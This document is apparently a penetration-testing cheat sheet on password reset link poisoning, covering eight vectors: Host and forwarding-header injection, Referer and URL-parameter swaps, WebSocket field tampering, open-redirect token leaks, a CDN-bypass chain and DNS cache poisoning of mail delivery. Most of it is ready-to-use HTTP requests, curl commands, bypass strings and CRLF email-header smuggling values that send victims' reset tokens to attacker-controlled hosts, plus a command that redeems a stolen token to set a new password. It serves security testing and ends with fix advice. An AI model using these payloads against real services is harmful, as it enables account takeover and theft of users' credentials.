# Password Reset Link Poisoning

## Overview

Attacker manipulates reset/magic link generation → token sent to attacker-controlled destination. Root cause: server trusts client-supplied inputs (headers, body params, WebSocket fields, DNS) when constructing reset URL.

Eight vectors:

| Variant | Injection Point | Method |
|---------|----------------|--------|
| 1 | `Host` header | Replace / suffix bypass / missing regex anchor |
| 2 | `X-Forwarded-Host` / alternative headers | Header override |
| 3 | `Referer` header | Replace with attacker URL |
| 4 | Client-supplied URL parameter | Body/JSON parameter swap |
| 5 | WebSocket message field | Parameter replacement |
| 6 | Open redirect + token in URL | Auth flow redirect manipulation |
| 7 | CDN bypass + regex bypass + Host header chain | Multi-stage bypass |
| 8 | DNS cache poisoning of mail delivery | MX record injection |

---

## Indicators of Vulnerability

- Password reset email link domain matches `Host` header sent in request
- App reflects `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, or `Forwarded` in outgoing email links
- `Referer` value appears as base URL in reset email link
- Reset body contains URL param (`resetPasswordUrl`, `callback_url`, `redirect_uri`, `return_url`, `next`) controlling link destination
- Passwordless login passes URL through WebSocket or API params
- Auth/SSO endpoint appends session tokens to client-controlled redirect destination
- DNS resolver shows low source port entropy or accepts fragmented IP responses
- CDN response headers (`X-Cache`, `Via`, `Server: Akamai`)

---

## Variant 1: Host Header Injection

```http
POST /password-reset HTTP/1.1
Host: attacker.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.example.com
```

### Domain suffix validation bypass (`?`)

```http
POST /password-reset HTTP/1.1
Host: attacker.example.com?.target.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.example.com
```

Other bypass chars:
```
attacker.example.com@target.example.com
target.example.com.attacker.example.com
target.example.com%00.attacker.example.com
target.example.com%0a%0d.attacker.example.com
```

### Reconnaissance

```bash
curl -s -D- -o /dev/null -H "Host: attacker.example.com" https://target.example.com/forgot-password

curl -s -X POST https://target.example.com/forgot-password \
  -H "Host: attacker.example.com?.target.example.com" \
  -d "email=your-test@example.com"
```

**Tooling:** Use `http://UNIQUE-ID.oast.pro/` as callback URL. When victim clicks poisoned link, token appears in oast.pro interaction log.

---

## Variant 2: Alternative Header Injection

```http
POST /password-reset HTTP/1.1
Host: target.example.com
X-Forwarded-Host: attacker.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.example.com
```

Full list (inject one at a time):
```
X-Forwarded-Host: attacker.example.com
X-Host: attacker.example.com
X-Forwarded-Server: attacker.example.com
X-Original-URL: attacker.example.com
X-Rewrite-URL: attacker.example.com
Forwarded: host=attacker.example.com
```

### Double Host header

```http
POST /password-reset HTTP/1.1
Host: target.example.com
Host: attacker.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.example.com
```

---

## Variant 3: Referer Header Injection

```http
POST /forgotpassword HTTP/1.1
Host: target.example.com
Referer: https://attacker.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.example.com
```

```bash
# Capture token from attacker listener, then redeem on legitimate site:
curl "https://target.example.com/reset?token=abc123secret"
```

**Recon tip:** Use Caido Match and Replace injecting Referer pointing to `http://UNIQUE-ID.oast.pro/` across all reset requests. Passively catches Referer-based poisoning alongside Host-based variants.

---

## Variant 4: Client-Supplied URL Parameter

```http
POST /api/password-reset HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@target.example.com",
  "resetPasswordUrl": "https://attacker.example.com"
}
```

Common parameter names:
```
resetPasswordUrl, callback_url, redirect_uri, return_url, next, returnTo, successUrl, continueUrl
```

```bash
curl -s -X POST https://target.example.com/api/password-reset \
  -H "Content-Type: application/json" \
  -d '{"email":"your-test@example.com","resetPasswordUrl":"http://UNIQUE-ID.oast.pro/"}'
```

### Email parameter manipulation

```
email=victim@target.example.com&email=attacker@attacker.example.com
{"email": ["victim@target.example.com", "attacker@attacker.example.com"]}
email=victim@target.example.com,attacker@attacker.example.com
email=victim@target.example.com%0A%0Dcc:attacker@attacker.example.com
email=victim@target.example.com%0A%0Dbcc:attacker@attacker.example.com
```

---

## Variant 5: WebSocket Parameter Injection

Original message:
```json
["victim@target.example.com", "https://target.example.com/login"]
```

Modified:
```json
["victim@target.example.com", "https://attacker.example.com"]
```

Victim receives: `https://attacker.example.com?quickLogin=XXXXXXXXXXXXXXXXXXXX`

Use captured token on legitimate endpoint: `https://target.example.com/login?quickLogin=XXXXXXXXXXXXXXXXXXXX`

```bash
# Enable WebSocket interception in Caido
# Trigger "send me a login link" feature
# Inspect WebSocket messages for URL-shaped values
```

---

## Variant 6: Open Redirect + Auth Token in URL

```
GET /authorize?redirectedFrom=http://attacker.example.com&status=login HTTP/1.1
Host: target.example.com
Cookie: [victim session]

HTTP/1.1 302 Found
Location: http://attacker.example.com/authorize-token?token=VICTIM_SESSION_TOKEN&redirectedFrom=http://attacker.example.com
```

Open redirect bypass patterns:
```
redirectedFrom=http://attacker.example.com
redirectedFrom=https://target.example.com.attacker.example.com
redirectedFrom=https://target.example.com@attacker.example.com
redirectedFrom=//attacker.example.com
redirectedFrom=https://target.example.com#.attacker.example.com
```

---

## Variant 7: CDN Bypass + Regex Anchor Bypass + Host Header Chain

### Stage 1: CDN bypass via origin IP discovery

```bash
bbot -t target.example.com -p subdomain-enum --output-modules subdomains -o bbot_out
cp bbot_out/subdomains.txt subdomains.txt

while read sub; do
  ip=$(dig +short $sub | head -1)
  if [ -n "$ip" ]; then
    status=$(curl -s -o /dev/null -w "%{http_code}" -H "Host: target.example.com" "http://$ip/login.html")
    if [ "$status" = "200" ]; then
      echo "MATCH (origin candidate): $sub ($ip)"
    fi
  fi
done < subdomains.txt
```

### Stage 2: IBM HTTP Server regex anchor bypass

```
# Vulnerable pattern (no $ anchor):
^www\.target\.example\.com

# Matches unintended:
www.target.example.com.attacker.example.com  ✓
```

```bash
curl -k -H "Host: www.target.example.com.attacker.example.com" \
     "https://ORIGIN_IP/forgot-password"
# 200 = $ anchor missing
```

### Stage 3: Password reset poisoning

```bash
curl -k -X POST "https://ORIGIN_IP/forgot-password" \
  -H "Host: www.target.example.com.attacker.example.com" \
  -d "email=victim@target.example.com"
```

Victim receives: `https://www.target.example.com.attacker.example.com/reset?token=SECRET_TOKEN`

```bash
curl -k -X POST "https://target.example.com/reset-password" \
  -d "token=SECRET_TOKEN&password=NewPassword1!"
```

### Identifying IBM HTTP Server

```bash
curl -sI https://target.example.com | grep -i server
# Server: IBM_HTTP_Server
```

---

## Variant 8: DNS Cache Poisoning of Email Delivery

App resolves recipient email domain via DNS to find MX. Vulnerable resolver → injected MX record → all reset emails intercepted.

**Kaminsky attack requirements:** predictable DNS source ports/transaction IDs; no DNSSEC; ability to trigger queries to target mail domain.
**IP fragmentation requirements:** resolver accepts fragmented IP responses (large EDNS buffer); no DNSSEC.

### Step 1: Identify resolver properties

```
test@0100000001.analysis.attacker.example.com
```

Observe source port distribution, DNSSEC, DNS cookies, fragmentation acceptance, EDNS buffer size.

```bash
# DNS Reset Checker tool:
# https://github.com/The-Login/DNS-Reset-Checker
```

### Step 3: Kaminsky-style poisoning

```
1. Trigger reset for victim@target-mail.example.com
2. App resolves target-mail.example.com MX
3. Flood resolver with spoofed DNS responses matching: transaction ID + source port + query name
4. Poisoned MX: target-mail.example.com → attacker mail server
5. All emails to @target-mail.example.com route to attacker's server
```

### Key statistics (146 tested apps)

```
DNSSEC enforcement:        9/146   (6.2%)
DNS cookies:               1/146   (0.7%)
0x20 encoding:             0/146   (0.0%)
Kaminsky-vulnerable:       2/146   (1.4%)
IP fragmentation-vulnerable: 62/146 (42.5%)
OWASP password reset compliance: ~19/146 (13%)
```

**Key notes:**
- Attacker doesn't need to compromise victim's email — DNS poisoning redirects app's outgoing SMTP at network level
- NAT/PAT can de-randomize UDP source ports even if resolver randomizes
- TLS for email only helps if certificates properly validated

---

## Validation

```bash
# Host header variant PoC
python3 -m http.server 80   # on attacker.example.com

curl -s -X POST https://target.example.com/forgot-password \
  -H "Host: attacker.example.com" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=victim@target.example.com"

# Incoming: GET /reset?token=SECRET_TOKEN HTTP/1.1

# Confirm token validity without changing password:
# Visit reset URL → 200 with "set new password" form = valid token
# Report token as evidence; don't change password
```

---

## Key Takeaways

1. **Root cause always same**: server constructs link using client-supplied value without server-side allowlist or hardcoded base URL.
2. **Fix**: never derive reset URL base from client input. Hardcode `BASE_URL`. If multi-tenancy requires dynamic URLs, use strict server-side allowlist.
3. **Test all header vectors**: `Host`, `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `Forwarded`, `Referer`, `Origin` on every reset/magic-link endpoint.
4. **CDN presence doesn't prevent attack**: origin IP discoverable via subdomain enumeration or historical DNS.
5. **Regex validation requires end anchors**: pattern without `$` passes for any string starting with expected prefix.
6. **Client-supplied body/WebSocket params as dangerous as headers**.
7. **DNS is overlooked vector**: IP fragmentation affects 42.5% of tested apps.
8. **Token-in-URL compounds open redirect impact**: non-validated redirect param + token appended = 1-click ATO.
9. **Always check oast.pro for passive discovery**: Caido Match and Replace injecting attacker headers/Referer across all traffic reveals poisoning vectors.
